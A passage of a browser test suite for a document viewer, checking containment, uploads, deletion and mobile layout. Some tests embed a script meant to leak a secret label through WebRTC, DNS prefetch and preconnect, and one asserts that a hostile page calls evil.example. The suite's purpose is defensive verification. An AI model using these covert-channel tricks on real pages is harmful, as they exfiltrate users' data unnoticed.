  const made = await (await scratch.signIn('commenter@bench.test')).post(`/api/docs/${doc}/proposals`, { intent: 'Reword', ops: [{ op: 'replace', block: blockId, html: 'Reworded in a policy check.' }] });
  assert.equal(made.status, 201);
  await page.getByRole('button', { name: /^proposals/ }).click();
  await page.getByText('Reword', { exact: true }).waitFor({ timeout: 15000 });
  await page.getByRole('button', { name: 'Accept' }).click();
  await frame.getByText('Reworded in a policy check.').waitFor(WAIT);
  await page.getByRole('button', { name: 'history' }).click();
  await page.getByRole('button', { name: 'Verify trail' }).click();
  await page.getByText('Trail intact').waitFor(WAIT);
  await page.getByRole('button', { name: 'manage' }).click();
  await page.getByRole('button', { name: 'Create a read-only link' }).click();
  const link = await page.locator('#lk').inputValue();

  await page.goto(link);
  await page.frameLocator('#frame').getByText('Reworded in a policy check.').waitFor(WAIT);
  await page.goto(`${scratch.base}/account`);
  await page.getByRole('heading', { name: 'Your account' }).waitFor(WAIT);
  await page.goto(`${scratch.base}/workspaces`);
  await page.getByRole('heading').first().waitFor(WAIT);
  await page.goto(`${scratch.base}/device`);
  await page.getByRole('button', { name: 'Deny' }).waitFor(WAIT);
  await page.goto(`${scratch.base}/login/link`);
  await page.getByText('already used or has expired').waitFor(WAIT);
  assert.deepEqual(policy, []);
  await context.close();
});

// Firefox and WebKit reject a read that is still on its way when the page is left (Chrome drops it with the page). The journey above failed this way once
// in WebKit on a Linux runner: it went on from Account after its heading showed and before its token list had answered. Here each such read is held until
// the next page is there, so the order does not depend on the machine's speed.
test('a page left while its own reads are on their way puts no error in the page: Account, and the viewer as it opens, as it polls and as it reads what changed since the last visit', async () => {
  const doc = await newDoc('journey: left before its reads answered');
  const { page, context } = await openAs('commenter@bench.test', doc);
  const errors = [];
  page.on('pageerror', (e) => errors.push(`${page.url()} ${e.message}`));
  await page.getByText('No open proposals.').waitFor(WAIT);
  /** The next read matching `glob` waits, once it is asked, until `release`. */
  async function hold(glob) {
    let asked, release; const asking = new Promise((ok) => { asked = ok; }), released = new Promise((ok) => { release = ok; });
    await page.route(glob, async (r) => { asked(); await released; await r.continue().catch(() => {}) /* the page that asked is gone */; }, { times: 1 });
    return { asking, release };
  }
  async function leaveFor(url, held) {
    await held.asking;
    await page.goto(`${scratch.base}${url}`);
    held.release();
  }
  await leaveFor('/workspaces', await hold('**/api/docs/*/proposals')); // the viewer reads again every 4 s
  let held = await hold('**/api/tokens');
  await page.goto(`${scratch.base}/account`);
  await leaveFor('/workspaces', held);
  held = await hold('**/api/docs/*/proposals');
  await page.goto(`${scratch.base}/d/${doc}`);
  await leaveFor('/workspaces', held);
  const block = (await owner.get(`/api/docs/${doc}`)).body.html.match(/<p\b[^>]*data-b="(b\d+)"/)[1];
  const made = await owner.post(`/api/docs/${doc}/proposals`, { intent: 'Reword', ops: [{ op: 'replace', block, html: 'Reworded while the commenter was away.' }] });
  assert.equal((await owner.post(`/api/proposals/${made.body.proposal.id}/accept`, { seenVersion: made.body.proposal.version })).status, 200);
  held = await hold('**/api/docs/*/revision/*'); // the blocks changed since the last visit glow
  await page.goto(`${scratch.base}/d/${doc}`);
  await leaveFor('/workspaces', held);
  await page.getByRole('heading').first().waitFor(WAIT);
  assert.deepEqual(errors, []);
  await context.close();
});

// docs/how-it-works.md, Viewer: in Chrome a document's script cannot send anything out through WebRTC, dns-prefetch or preconnect, in the viewer,
// on its read-only link or opened at its own address. Chrome drops resource hints in incognito contexts, Playwright's default, so this journey uses a normal
// (temporary) profile, and the same document opened outside Herculaneum must reach every listener, or the check proves nothing.
// Chrome's network log records each host name it resolves; .localhost names resolve on this computer, so nothing reaches a DNS server.
async function phoningHomeJourney(sc, own) {
  const integrity = await bridgeHash(sc, own);
  const places = ['viewer', 'link', 'outside'];
  const ports = {};
  for (const p of places) ports[p] = await loopbackPorts();
  const outside = http.createServer((req, res) => { res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' }); res.end(phoningHome('outside', ports.outside, null, integrity)); });
  await new Promise((r) => outside.listen(0, '127.0.0.1', r));
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'herc-chrome-'));
  const netlog = path.join(dir, 'netlog.json');
  let context;
  try {
    const doc = await newDoc('journey: phoning home', phoningHome('viewer', ports.viewer, null, integrity), sc, own);
    const linked = await own.post('/api/docs', { title: 'journey: phoning home by link', html: phoningHome('link', ports.link, null, integrity) });
    const { link } = (await own.post(`/api/docs/${linked.body.id}/access`, { link: true })).body;
    assert.ok(link, 'the owner gets a read-only link');

    context = await launchChromeProfile(path.join(dir, 'profile'), { args: [`--log-net-log=${netlog}`] });
    const me = await sc.signIn('owner@bench.test');
    await context.addCookies(me.cookie.split('; ').map((c) => ({ name: c.slice(0, c.indexOf('=')), value: c.slice(c.indexOf('=') + 1), url: sc.base })));
    const ran = {};
    for (const [place, url] of [['viewer', `${sc.base}/d/${doc}`], ['link', link]]) {
      const page = await context.newPage();
      await page.goto(url);
      const out = page.frameLocator('iframe').locator('#out');
      await out.filter({ hasNotText: 'waiting' }).waitFor(WAIT);
      ran[place] = await out.innerText();
    }
    const page = await context.newPage();
    await page.goto(`http://127.0.0.1:${outside.address().port}/`);
    await page.locator('#out').filter({ hasText: 'sent' }).waitFor(WAIT);
    await until(() => ports.outside.hits.udp > 0 && ports.outside.hits.tcp > 0, 'the document opened outside Herculaneum to reach its STUN and preconnect listeners');
    await context.close();
    context = null;

    for (const place of ['viewer', 'link']) assert.match(ran[place], /^(sent|refused)/, `the document's script reaches its end on the ${place} page, so it made every attempt`);
    const resolved = new Set(fs.readFileSync(netlog, 'utf8').match(/[\w.-]+\.leak\.localhost/g));
    for (const name of [`markup.outside.leak.localhost`, `${SECRET_LABEL}.outside.leak.localhost`, `pre-${SECRET_LABEL}.outside.leak.localhost`]) assert.ok(resolved.has(name), `outside Herculaneum, Chrome resolves ${name}`);
    assert.deepEqual([...resolved].filter((n) => !n.endsWith('.outside.leak.localhost')), [], 'no host name from the viewer, the link page or the document\'s own address reaches Chrome\'s network stack');
    assert.deepEqual({ viewer: ports.viewer.hits, link: ports.link.hits }, { viewer: { udp: 0, tcp: 0 }, link: { udp: 0, tcp: 0 } }, 'no WebRTC packet or preconnect connection leaves the viewer or the link page');
  } finally {
    await context?.close();
    outside.close(); outside.closeAllConnections();
    for (const p of places) ports[p].close();
    fs.rmSync(dir, { recursive: true, force: true });
  }
}

test('a document\'s script cannot send data out through WebRTC, dns-prefetch or preconnect, in the viewer, on its read-only link or at its own address', needsScripts, () => phoningHomeJourney(scratch, owner));

// HERC-249 part frame-domain: the same promise holds when the frames come from a second domain (the app is 127.0.0.1, the frames localhost).
test('a document\'s script cannot send data out in the viewer, on its read-only link or at its own address when the frames come from a second domain', needsScripts, async () => {
  const sc = await startScratch({ frameDomain: 'localhost', seed: false });
  try { await phoningHomeJourney(sc, await sc.signIn('owner@bench.test', 'Owner')); } finally { await sc.stop(); }
});

// ---- Firefox and WebKit: the document's scripts run in the runner, so nothing leaves ----

/** Process ids of this run's WebKit processes, by their Playwright install path. */
const webkitPids = () => new Set(execFileSync('/bin/ps', ['-axo', 'pid=,command='], { encoding: 'utf8' }).split('\n').filter((l) => /ms-playwright\/webkit/.test(l)).map((l) => l.trim().split(/\s+/)[0]));

// Firefox as installed starts speculative DNS and connections (dns-prefetch, preconnect); Playwright turns them off, which would make the check prove nothing.
const FIREFOX_SPECULATIVE = { 'network.dns.disablePrefetch': false, 'network.dns.disablePrefetchFromHTTPS': false, 'network.http.speculative-parallel-limit': 6, 'network.predictor.enabled': true, 'network.prefetch-next': true };

async function runnerPhoningHome(t, sc, own) {
  const lan = lanAddress();
  assert.ok(lan, 'this computer needs a network address: Firefox sends WebRTC to a STUN server only from a non-loopback interface, and the document opened outside Herculaneum must reach it');
  const integrity = await bridgeHash(sc, own);
  const places = ['viewer', 'link', 'outside'];
  const ports = {};
  for (const p of places) ports[p] = await loopbackPorts(lan);
  const outside = http.createServer((req, res) => { res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' }); res.end(phoningHome('outside', ports.outside, lan, integrity)); });
  await new Promise((r) => outside.listen(0, '127.0.0.1', r));
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), `herc-${ENGINE}-`));
  const mozLog = path.join(dir, 'moz.log');
  const dnsLog = path.join(dir, 'mdns.log');
  let context, logger;
  try {
    const doc = await newDoc('journey: phoning home', phoningHome('viewer', ports.viewer, lan, integrity), sc, own);
    const linked = await own.post('/api/docs', { title: 'journey: phoning home by link', html: phoningHome('link', ports.link, lan, integrity) });
    const { link } = (await own.post(`/api/docs/${linked.body.id}/access`, { link: true })).body;
    assert.ok(link, 'the owner gets a read-only link');

    // Looked-up names: Firefox logs each host it resolves; WebKit's own network process asks mDNSResponder, whose log (macOS) names its client process.
    const darwin = process.platform === 'darwin';
    if (ENGINE === 'webkit' && darwin) {
      logger = spawn('/usr/bin/log', ['stream', '--predicate', 'process == "mDNSResponder"', '--level', 'debug', '--style', 'compact'], { stdio: ['ignore', fs.openSync(dnsLog, 'w'), 'ignore'] });
      await new Promise((r) => setTimeout(r, 1500));
    }
    const launch = ENGINE === 'firefox'
      ? firefox.launchPersistentContext(path.join(dir, 'profile'), { headless: true, firefoxUserPrefs: FIREFOX_SPECULATIVE, env: { ...process.env, MOZ_LOG: 'nsHostResolver:5', MOZ_LOG_FILE: mozLog } })
      : webkit.launchPersistentContext(path.join(dir, 'profile'), { headless: true });
    context = await launch;
    const me = await sc.signIn('owner@bench.test');
    await context.addCookies(me.cookie.split('; ').map((c) => ({ name: c.slice(0, c.indexOf('=')), value: c.slice(c.indexOf('=') + 1), url: sc.base })));
    // With frames from a second domain the browser must look up that one name to load the frame, whatever the document does: a plain document read first names it,
    // and the phoning-home pages may look up nothing more.
    let controlEnds = 0;
    if (sc.frameDomain && darwin && logger) {
      const calm = await newDoc('journey: control', '<p>nothing to send</p>', sc, own);
      const page = await context.newPage();
      await page.goto(`${sc.base}/d/${calm}`);
      await page.frameLocator('iframe').locator('p').waitFor(WAIT);
      await new Promise((r) => setTimeout(r, 1500));
      controlEnds = fs.statSync(dnsLog).size;
    }
    const ran = {}, refused = {};
    for (const [place, url] of [['viewer', `${sc.base}/d/${doc}`], ['link', link]]) {
      const page = await context.newPage();
      await page.goto(url);
      const out = page.frameLocator('iframe').locator('#out');
      await out.filter({ hasNotText: 'waiting' }).waitFor(WAIT);
      await page.waitForTimeout(4000); // speculative lookups and connections start a moment after load
      ran[place] = await out.innerText();
      refused[place] = await page.frames().find((f) => f !== page.mainFrame()).evaluate(() => window.hercRunner.refusals.slice());
    }
    const insideEnds = darwin && logger ? await (async () => { await new Promise((r) => setTimeout(r, 1500)); return fs.statSync(dnsLog).size; })() : 0;
    const wkInside = webkitPids();
    const page = await context.newPage();
    await page.goto(`http://127.0.0.1:${outside.address().port}/`);
    await page.locator('#out').filter({ hasNotText: 'waiting' }).waitFor(WAIT);
    await until(() => ports.outside.hits.udp > 0 && ports.outside.hits.tcp > 0, 'the document opened outside Herculaneum to reach its STUN and preconnect listeners');
    await page.waitForTimeout(2000);
    const wkAll = new Set([...wkInside, ...webkitPids()]);
    if (logger) await new Promise((r) => setTimeout(r, 1500));
    await context.close();
    context = null;

    // The engine has no WebRTC, so the script ends at its RTCPeerConnection line, after it asked for its two hint links: the guard refused both.
    for (const place of ['viewer', 'link']) {
      assert.equal(ran[place], 'refused: ReferenceError', `the document's script ran on the ${place} page and made every attempt`);
      assert.deepEqual(refused[place], ['create <link>: refused element', 'create <link>: refused element'], `${place}: the guard refused both hint links the script made`);
    }
    assert.deepEqual({ viewer: ports.viewer.hits.udp + ports.viewer.hits.tcp, link: ports.link.hits.udp + ports.link.hits.tcp }, { viewer: 0, link: 0 }, 'no WebRTC packet or preconnect connection leaves the viewer or the link page');
    assert.ok(ports.outside.hits.udp > 0 && ports.outside.hits.tcp > 0, 'the same document opened outside Herculaneum reaches both listeners');
    if (ENGINE === 'firefox') {
      const files = fs.readdirSync(dir).filter((f) => f.startsWith('moz.log'));
      const resolved = new Set(files.flatMap((f) => fs.readFileSync(path.join(dir, f), 'utf8').match(/[\w.-]+\.leak\.localhost/g) ?? []));
      for (const name of ['markup.outside.leak.localhost', `${SECRET_LABEL}.outside.leak.localhost`]) assert.ok(resolved.has(name), `outside Herculaneum, Firefox resolves ${name}`);
      assert.deepEqual([...resolved].filter((n) => !n.endsWith('.outside.leak.localhost')), [], 'no host name from the viewer, the link page or the document\'s own address is looked up');
    } else if (darwin) {
      logger.kill();
      const log = fs.readFileSync(dnsLog, 'utf8');
      const lookups = (text) => text.split('\n').flatMap((l) => { const m = l.match(/(?:START -- qname|getaddrinfo start -- .*hostname): <mask\.hash: '([^']+)'>.*client pid: (\d+) \(/); return m && wkAll.has(m[2]) ? [m[1]] : []; });
      const cut = Buffer.from(log).subarray(0, insideEnds).toString().length;
      assert.ok(lookups(log.slice(cut)).length > 0, 'outside Herculaneum, WebKit asks the system resolver for the document\'s names');
      const cutOf = (n) => Buffer.from(log).subarray(0, n).toString().length;
      const allowed = new Set(sc.frameDomain ? lookups(log.slice(0, cutOf(controlEnds))) : []);
      assert.equal(allowed.size, sc.frameDomain ? 1 : 0, 'a plain document looks up the frame domain\'s name and nothing else');
      assert.deepEqual(lookups(log.slice(0, cut)).filter((n) => !allowed.has(n)), [], 'WebKit looks up no name for the viewer, the link page or the document\'s own address, beyond the frame domain\'s');
    } else {
      t.skip('WebKit\'s name-lookup check reads the macOS resolver log (mDNSResponder); the other checks of this journey ran and passed');
    }
  } finally {
    logger?.kill();
    await context?.close();
    outside.close(); outside.closeAllConnections();
    for (const p of places) ports[p].close();
    fs.rmSync(dir, { recursive: true, force: true });
  }
}

// `sc` is the scratch server and `own` its owner: the same promise is kept on the app's own address and when the frames come from a second domain.
test('outside Chrome-family browsers a document\'s script runs in the runner and cannot send data out through WebRTC, dns-prefetch or preconnect, in the viewer, on its read-only link or at its own address', { skip: NATIVE && 'Chrome has its own journey above' }, (t) => runnerPhoningHome(t, scratch, owner));

// Intent (HERC-249 part frame-domain): with HERC_FRAME_DOMAIN set, the production setup, the runner served there still sends nothing out.
test('outside Chrome-family browsers a document\'s script in the runner sends nothing out in the viewer, on its read-only link or at its own address when the frames come from a second domain', { skip: NATIVE && 'Chrome has its own journey above' }, async (t) => {
  const sc = await startScratch({ frameDomain: 'localhost', seed: false });
  try { await runnerPhoningHome(t, sc, await sc.signIn('owner@bench.test', 'Owner')); } finally { await sc.stop(); }
});

// Upload a page (backlog F46). The pages are benchmark documents 01 (plain note), 23 (Chart.js report) and 20 (hostile input).
const CORPUS = (dir) => path.join(ROOT, 'bench', 'corpus', dir, 'doc.html');
// Page 20's own script tries to navigate its frame outside, so the viewer shows its notice instead (viewer containment).
const UPLOADED = [
  { file: CORPUS('01-plain-note'), title: 'Notes from the dispatch sync, 14 January', seen: 'Lena joined for the last ten minutes' },
  { file: CORPUS('23-chartjs-report'), title: 'Courier earnings review, 2026', seen: 'What couriers earned in 2026' },
  { file: CORPUS('20-hostile-input'), title: 'Stress page', seen: 'Herculaneum stopped this document from opening another page.' },
];

async function openHome(email) {
  const context = await browser.newContext();
  const me = await scratch.signIn(email);
  await context.addCookies(me.cookie.split('; ').map((c) => ({ name: c.slice(0, c.indexOf('=')), value: c.slice(c.indexOf('=') + 1), url: scratch.base })));
  const page = await context.newPage();
  await page.goto(scratch.base);
  return { page, context };
}

test('three pages chosen on the home page become private documents that open, and the page loading outside files says which will not run', needsClicks, async () => {
  const { page, context } = await openHome('uploader@bench.test');
  await page.getByRole('heading', { name: 'Upload a page' }).waitFor(WAIT);
  const chooser = page.waitForEvent('filechooser', WAIT);
  await page.getByRole('button', { name: 'choose files' }).click();
  await (await chooser).setFiles(UPLOADED.map((u) => u.file));
  const links = page.locator('#upres li > a');
  await links.nth(2).waitFor(WAIT);
  for (const u of UPLOADED) await page.locator('#upres li', { hasText: u.title }).waitFor(WAIT);

  const warned = page.locator('#upres .warn');
  assert.equal(await warned.count(), 2, 'the Chart.js report and the hostile page load files from outside; the plain note does not');
  assert.match(await page.locator('#upres li', { hasText: 'Stress page' }).locator('.warn').innerText(), /stylesheet: https:\/\/evil\.example\/x\.css[\s\S]*image: https:\/\/evil\.example\/pixel\.gif/);
  assert.equal(await page.locator('#upres li', { hasText: 'Notes from the dispatch sync' }).locator('.warn').count(), 0);
  const warning = await page.locator('#upres li', { hasText: 'Courier earnings review, 2026' }).locator('.warn').innerText();
  assert.match(warning, /will not run in the viewer/);
  assert.match(warning, /script: https:\/\/cdnjs\.cloudflare\.com\/ajax\/libs\/Chart\.js\/4\.4\.1\/chart\.umd\.min\.js/);
  assert.match(warning, /stylesheet: https:\/\/fonts\.googleapis\.com/);

  for (const u of UPLOADED) {
    await page.goto(scratch.base);
    await page.getByRole('link', { name: new RegExp(`^${u.title.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')}`) }).first().click();
    await page.waitForURL(/\/d\/\w+$/, WAIT);
    await page.frameLocator('#frame').getByText(u.seen).first().waitFor({ ...WAIT, state: 'attached' });
  }

  const other = await scratch.signIn('commenter@bench.test');
  assert.equal((await other.get('/api/docs')).body.some((d) => UPLOADED.some((u) => u.title === d.title)), false, 'uploads are private');
  await context.close();
});

test('files dropped on the home page are added, and one that is not an HTML page is refused with a message', async () => {
  const { page, context } = await openHome('dropper@bench.test');
  await page.getByRole('heading', { name: 'Upload a page' }).waitFor(WAIT);
  await page.evaluate(() => {
    const dt = new DataTransfer();
    dt.items.add(new File(['<title>Dropped one</title><p>one</p>'], 'one.html', { type: 'text/html' }));
    dt.items.add(new File(['%PDF-1.4'], 'plan.pdf', { type: 'application/pdf' }));
    dt.items.add(new File(['<title>Dropped two</title><p>two</p>'], 'two.htm', { type: 'text/html' }));
    document.getElementById('drop').dispatchEvent(new DragEvent('drop', { dataTransfer: dt, bubbles: true, cancelable: true }));
  });
  await page.locator('#upres li', { hasText: 'Dropped one' }).waitFor(WAIT);
  await page.locator('#upres li', { hasText: 'Dropped two' }).waitFor(WAIT);
  await page.locator('#upres li.bad', { hasText: 'plan.pdf was not added: only .html and .htm files can be added.' }).waitFor(WAIT);
  await context.close();
});

test('the Report link on a document page and on a read-only link page sends the report under the page policy', needsClicks, async () => {
  const doc = await newDoc('journey: report a page');
  for (const shared of [false, true]) {
    const { page, context, policy } = await openWatched(doc, { shared });
    page.on('dialog', (d) => { assert.fail(`the browser's own ${d.type()} box opened`); });
    const sent = page.waitForResponse((r) => r.url().endsWith('/report') && r.request().method() === 'POST', WAIT);
    await page.locator('#report').click();
    await page.getByRole('dialog', { name: /What is wrong with this page/ }).getByRole('textbox').fill('phishing page'); await page.keyboard.press('Enter');
    assert.equal((await sent).status(), 201, shared ? 'share page' : 'document page');
    await page.locator('#rmsg').getByText('the operator was told').waitFor(WAIT);
    assert.deepEqual(policy, [], 'no policy violation');
    await context.close();
  }
});

// F63, a bug: on a phone the viewer's frame was 150px tall, because the stylesheet's 60vh never applied, so a reader saw a few lines above the side panel.
test('on a phone the viewer\'s document frame is at least 60% of the screen tall with the side panel a sheet below it, and a read-only link\'s frame is at least as tall', async () => {
  const PHONE = { width: 390, height: 844 };
  const tall = 0.6 * PHONE.height;
  const doc = await newDoc('journey: read on a phone');
  const { page, frame, context } = await openAs('owner@bench.test', doc, { viewport: PHONE });
  await firstBlock(frame).waitFor(WAIT);
  await page.locator('#side.sheet').waitFor(WAIT);
  const viewer = await page.evaluate(() => { const f = document.querySelector('#frame').getBoundingClientRect(); return { height: f.height, bottom: f.bottom, side: document.querySelector('#side').getBoundingClientRect().top }; });
  assert.ok(viewer.height >= tall, `the viewer's frame is ${viewer.height}px tall, less than ${tall}px`);
  assert.ok(viewer.side >= viewer.bottom - 1, `the side panel starts at ${viewer.side}px, above the frame's bottom at ${viewer.bottom}px`);
  await context.close();
  const reader = await browser.newContext({ viewport: PHONE });
  const shared = await reader.newPage();
  await shared.goto((await owner.post(`/api/docs/${doc}/access`, { link: true })).body.link);
  await firstBlock(shared.frameLocator('#frame')).waitFor(WAIT);
  const height = await shared.evaluate(() => document.querySelector('#frame').getBoundingClientRect().height);
  assert.ok(height >= tall - 1, `the read-only link's frame is ${height}px tall, less than ${tall}px`);
  await reader.close();
});

// F89, a bug: on a phone a title that wraps the read-only link page's header pushed its footer, with the Report link and the legal links, below the screen,
// because the stage's height assumed a one-line header.
test('on a phone a read-only link page whose title wraps its header shows its footer, with the Report and legal links, without scrolling the page', async () => {
  const PHONE = { width: 390, height: 844 };
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'herc-legal-'));
  // An operator's details turn on the legal pages, and with them the footer's Terms, Privacy and Legal notice links.
  const app = await startServer({ port: 0, dataDir: dir, dbFile: path.join(dir, 'herculaneum.db'), config: authConfig({}), settings: serverSettings({ HERC_OPERATOR: 'Maison Lumière SAS', HERC_CONTACT: 'contact@example.org' }) });
  const base = `http://127.0.0.1:${app.port}`;
  const reader = await browser.newContext({ viewport: PHONE });
  try {
    const ann = await signIn(base, 'ann@example.org', 'Ann');
    const id = (await ann.post('/api/docs', { title: 'Quarterly review of the north gate restoration works and the plaster samples', html: REVIEW })).body.id;
    const page = await reader.newPage();
    await page.goto((await ann.post(`/api/docs/${id}/access`, { link: true })).body.link);
    await firstBlock(page.frameLocator('#frame')).waitFor(WAIT);
    const m = await page.evaluate(() => ({ screen: innerHeight, page: document.documentElement.scrollHeight, header: document.querySelector('header').getBoundingClientRect().height,
      oneLine: parseFloat(getComputedStyle(document.documentElement).getPropertyValue('--head-h')),
      links: [...document.querySelectorAll('footer a')].map((a) => ({ text: a.textContent, bottom: a.getBoundingClientRect().bottom })) }));
    assert.ok(m.header > m.oneLine + 1, `the header is ${m.header}px tall, one line, so the title did not wrap it`);
    assert.deepEqual(m.links.map((l) => l.text), ['Report this page', 'Terms', 'Privacy', 'Legal notice']);
    for (const l of m.links) assert.ok(l.bottom <= m.screen, `${l.text} ends at ${l.bottom}px, below the ${m.screen}px screen`);
    assert.ok(m.page <= m.screen, `the page is ${m.page}px tall, taller than the ${m.screen}px screen`);
  } finally { await reader.close(); app.server.close(); fs.rmSync(dir, { recursive: true, force: true }); }
});

// F59: the owner's words ask for a delete that needs the title typed, and an account page that erases the person.
const SHOTS = process.env.HERC_SHOTS;
const shot = async (page, name) => { if (SHOTS) { fs.mkdirSync(SHOTS, { recursive: true }); await page.screenshot({ path: path.join(SHOTS, name) }); } };

test('Delete document asks for the exact title; the document then answers 404 to its owner, the others and its link', needsClicks, async () => {
  const doc = await newDoc('journey: delete me');
  const link = (await owner.post(`/api/docs/${doc}/access`, { link: true })).body.link.replace(/^https?:\/\/[^/]+/, '');
  const editor = await openAs('editor@bench.test', doc);
  await editor.page.getByRole('button', { name: 'manage' }).click();
  await editor.page.getByText('Collection').first().waitFor(WAIT);
  assert.equal(await editor.page.getByText('Delete this document').count(), 0, 'an editor is not offered the delete');
  await editor.context.close();

  const { page, context } = await openAs('owner@bench.test', doc);
  await page.getByRole('button', { name: 'manage' }).click();
  await page.getByText('Delete this document').waitFor(WAIT);
  await page.getByLabel('Document title').fill('journey: delete');
  await shot(page, 'delete-before-submit.png');
  await page.getByRole('button', { name: 'Delete document' }).click();
  await page.locator('#dterr').getByText('type the document title exactly').waitFor(WAIT);
  await shot(page, 'delete-wrong-title.png');
  assert.equal((await owner.get(`/api/docs/${doc}`)).status, 200, 'a wrong title deletes nothing');

  await page.getByLabel('Document title').fill('journey: delete me');
  await page.getByRole('button', { name: 'Delete document' }).click();
  await page.waitForURL(`${scratch.base}/`, WAIT);
  assert.equal(await page.getByText('journey: delete me').count(), 0, 'the home page no longer lists it');
  await shot(page, 'delete-home-after.png');
  assert.equal((await page.goto(`${scratch.base}/d/${doc}`)).status(), 404);
  assert.equal((await owner.get(`/api/docs/${doc}`)).status, 404);
  assert.equal((await fetch(scratch.base + link)).status, 404);
  await context.close();
});

// HERC-329 part find-delete, from the alpha user's ask that the owner of an artifact be able to delete it: the side panel's tab is named Manage, and
// the owner finds Delete in the palette, the header's page menu and each Home tile's menu. Nobody else is offered any of them.
test('the side panel tab is named Manage, not People', async () => {
  const doc = await newDoc('journey: manage tab');
  const { page, context } = await openAs('owner@bench.test', doc);
  await page.getByRole('button', { name: 'manage' }).waitFor(WAIT);
  assert.equal(await page.getByRole('button', { name: /^people/ }).count(), 0);
  await page.keyboard.press('Control+k');
  await page.getByRole('combobox').fill('open manage');
  await page.getByRole('option', { name: /Open manage/ }).waitFor(WAIT);
  await page.keyboard.press('Enter');
  await page.getByText('General access').waitFor(WAIT);
  await context.close();
});

test('the palette command Delete this document opens Manage with the title field focused, for the owner only', needsClicks, async () => {
  const doc = await newDoc('journey: palette delete');
  const editor = await openAs('editor@bench.test', doc);
  await editor.page.getByRole('button', { name: 'manage' }).waitFor(WAIT);
  await editor.page.keyboard.press('Control+k');
  await editor.page.getByRole('combobox').fill('delete this');
  await editor.page.getByText('Nothing matches.').waitFor(WAIT);
  assert.equal(await editor.page.getByRole('option', { name: /Delete this document/ }).count(), 0, 'an editor is not offered the command');
  await editor.context.close();

  const { page, context } = await openAs('owner@bench.test', doc);
  await page.getByRole('button', { name: 'manage' }).waitFor(WAIT);
  await page.keyboard.press('Control+k');
  await page.getByRole('combobox').fill('delete this');
  await page.getByRole('option', { name: /Delete this document/ }).waitFor(WAIT);
  await page.keyboard.press('Enter');
  await page.getByLabel('Document title').waitFor(WAIT);
  await page.waitForFunction(() => document.activeElement && document.activeElement.id === 'dt', null, WAIT);
  await page.keyboard.type('journey: palette delete');
  await page.getByRole('button', { name: 'Delete document' }).click();
  await page.waitForURL(`${scratch.base}/`, WAIT);
  assert.equal((await owner.get(`/api/docs/${doc}`)).status, 404);
  await context.close();
});

test('the header’s Page menu holds Delete page…, which asks for the exact title in a dialog that Escape and Cancel close, for the owner only', needsClicks, async () => {
  const doc = await newDoc('journey: header delete');
  const editor = await openAs('editor@bench.test', doc);
  await editor.page.getByRole('button', { name: 'manage' }).waitFor(WAIT);
  assert.equal(await editor.page.getByRole('button', { name: 'Page menu' }).count(), 0, 'an editor is not offered the menu');
  await editor.context.close();

  const { page, context } = await openAs('owner@bench.test', doc);
  await page.getByRole('button', { name: 'Page menu' }).click();
  await page.getByRole('menuitem', { name: 'Delete page…' }).click();
  const dlg = page.getByRole('dialog', { name: 'Delete this document' });
  await dlg.waitFor(WAIT);
  await page.keyboard.press('Escape');
  await dlg.waitFor({ state: 'detached', ...WAIT });
  await page.getByRole('button', { name: 'Page menu' }).click();
  await page.getByRole('menuitem', { name: 'Delete page…' }).click();
  await dlg.waitFor(WAIT);
  await dlg.getByRole('button', { name: 'Cancel' }).click();
  await dlg.waitFor({ state: 'detached', ...WAIT });
  assert.equal((await owner.get(`/api/docs/${doc}`)).status, 200, 'closing the dialog deletes nothing');
  await page.getByRole('button', { name: 'Page menu' }).click();
  await page.getByRole('menuitem', { name: 'Delete page…' }).click();
  await dlg.waitFor(WAIT);
  await dlg.getByLabel('Document title').fill('journey: header delet');
  await dlg.getByRole('button', { name: 'Delete document' }).click();
  await dlg.locator('#dterr').getByText('type the document title exactly').waitFor(WAIT);
  await dlg.getByLabel('Document title').fill('journey: header delete');
  await dlg.getByRole('button', { name: 'Delete document' }).click();
  await page.waitForURL(`${scratch.base}/`, WAIT);
  assert.equal((await owner.get(`/api/docs/${doc}`)).status, 404);
  await context.close();
});

test('a Home tile the person owns has a menu with Delete…, and a tile they only edit has none', needsClicks, async () => {
  const doc = await newDoc('journey: tile delete');
  const editor = await openAs('editor@bench.test', doc);
  await editor.page.goto(scratch.base + '/');
  await editor.page.getByText('journey: tile delete').first().waitFor(WAIT);
  assert.equal(await editor.page.getByRole('button', { name: 'Menu for journey: tile delete' }).count(), 0, 'an editor is not offered the tile menu');
  await editor.context.close();

  const { page, context } = await openAs('owner@bench.test', doc);
  await page.goto(scratch.base + '/');
  await page.getByRole('button', { name: 'Menu for journey: tile delete' }).click();
  await page.getByRole('menuitem', { name: 'Delete…' }).click();
  const dlg = page.getByRole('dialog', { name: 'Delete this document' });
  await dlg.waitFor(WAIT);
  await page.keyboard.press('Escape');
  await dlg.waitFor({ state: 'detached', ...WAIT });
  await page.getByRole('button', { name: 'Menu for journey: tile delete' }).click();
  await page.getByRole('menuitem', { name: 'Delete…' }).click();
  await dlg.getByLabel('Document title').fill('journey: tile delete');
  await dlg.getByRole('button', { name: 'Delete document' }).click();
  await page.waitForURL(`${scratch.base}/`, WAIT);
  await page.waitForFunction(() => !document.body.innerText.includes('journey: tile delete'), null, WAIT);
  assert.equal((await owner.get(`/api/docs/${doc}`)).status, 404);
  await context.close();
});

test('F70: an invitation to a workspace waits on the home page until the invited person accepts it, then the workspace is theirs', needsClicks, async () => {
  const w = await passwordServer(['ann', 'dee'], { workspaces: 'multi' });
  try {
    const { ann, dee } = w.people;
    const team = (await ann.post('/api/workspaces', { name: 'Acme crew' })).body.id;
    assert.equal((await ann.post(`/api/workspaces/${team}/members`, { user: 'dee@acme.com', role: 'member' })).status, 200);
    const context = await browser.newContext();
    await context.addCookies(dee.cookies().map((c) => ({ ...c, url: w.base })));
    const page = await context.newPage();
    await page.goto(`${w.base}/`);
    await page.getByRole('heading', { name: 'Invitations' }).waitFor(WAIT);
    await page.getByText('Acme crew').waitFor(WAIT);
    assert.deepEqual((await dee.get('/api/workspaces')).body.map((x) => x.name), ["dee's space"], 'not a member before accepting');
    await page.getByRole('button', { name: 'Accept' }).click();
    await page.waitForURL(/\/workspaces\?w=/, WAIT);
    await page.getByRole('heading', { name: 'Acme crew' }).waitFor(WAIT);
    assert.deepEqual((await dee.get('/api/workspaces')).body.map((x) => x.name).sort(), ['Acme crew', "dee's space"]);
    await context.close();
  } finally { w.close(); }
